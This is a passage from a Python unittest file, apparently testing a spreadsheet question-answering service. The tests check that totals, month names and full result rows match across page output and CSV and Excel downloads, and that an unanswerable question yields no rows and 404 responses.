    def test_totals_are_the_same_in_the_sample_the_rows_and_the_files(self) -> None:
        answer = self.answers["45 totals"]
        expected = {f"Product {number:02d}": 100 + (number * 7) % 45 for number in range(45)}
        expected["Product 00"] += 50.5

        self.assertEqual(len(rows_of(answer)), 20)
        self.assertEqual(dict(map(tuple, self._rows("45 totals"))), expected)
        _status, _headers, content = read_of(answer, "/execution/download?format=csv")
        (header, *in_csv) = _read_csv(content)
        self.assertEqual(header, ["Product", "Total sales"])
        self.assertEqual({name: float(total) for name, total in in_csv}, expected)
        _status, _headers, content = read_of(answer, "/execution/download?format=xlsx")
        (header, *in_excel) = _read_excel(content)
        self.assertEqual(header, ["Product", "Total sales"])
        self.assertEqual(dict(map(tuple, in_excel)), expected)

    def test_a_month_of_a_sheet_without_years_has_its_name_in_a_file(self) -> None:
        """It is stored as "month-01". The page writes "January" for it, and so do the files."""

        answer = self.answers["months by name"]
        expected = {"January": 150, "February": 200, "December": 10}

        # The page gets the stored form with its type, and writes the name itself.
        self.assertEqual(
            dict(map(tuple, self._rows("months by name"))),
            {"month-01": 150, "month-02": 200, "month-12": 10},
        )
        (month, _total) = answer["execution"]["result_columns"]
        self.assertEqual(month["data_type"], "period")
        _status, _headers, content = read_of(answer, "/execution/download?format=csv")
        (header, *in_csv) = _read_csv(content)
        self.assertEqual(header, ["Month", "Total sales"])
        self.assertEqual({name: float(total) for name, total in in_csv}, expected)
        _status, _headers, content = read_of(answer, "/execution/download?format=xlsx")
        self.assertEqual(dict(map(tuple, _read_excel(content)[1:])), expected)

    def test_a_question_that_reuses_a_calculation_gets_all_rows_too(self) -> None:
        first, again = self.answers["a long list"], self.answers["the same list again"]

        self.assertEqual(
            first["execution"]["execution_id"],
            again["execution"]["execution_id"],
        )
        self.assertNotEqual(first["run"]["run_id"], again["run"]["run_id"])
        self.assertEqual(self._rows("the same list again"), self._rows("a long list"))
        csv_address, excel_address = _ALL_OF_IT[1:]
        self.assertEqual(read_of(again, csv_address)[2], read_of(first, csv_address)[2])
        # An Excel file also holds the time at which it was made.
        self.assertEqual(
            _read_excel(read_of(again, excel_address)[2]),
            _read_excel(read_of(first, excel_address)[2]),
        )

    def test_edit_mode_has_the_full_result_as_well(self) -> None:
        self.assertEqual(
            self._rows("edit mode"),
            [list(row) for row in _LONG_LIST[1:]],
        )

    def test_a_question_without_an_answer_has_no_rows_and_no_file(self) -> None:
        answer = self.answers["no answer"]

        self.assertEqual(
            notes_of(answer),
            {"planner_cannot_answer": "The sheet has no column with salaries."},
        )
        for address in _ALL_OF_IT:
            status, _headers, content = read_of(answer, address)
            self.assertEqual(status, 404, content)


if __name__ == "__main__":  # pragma: no cover
    unittest.main()
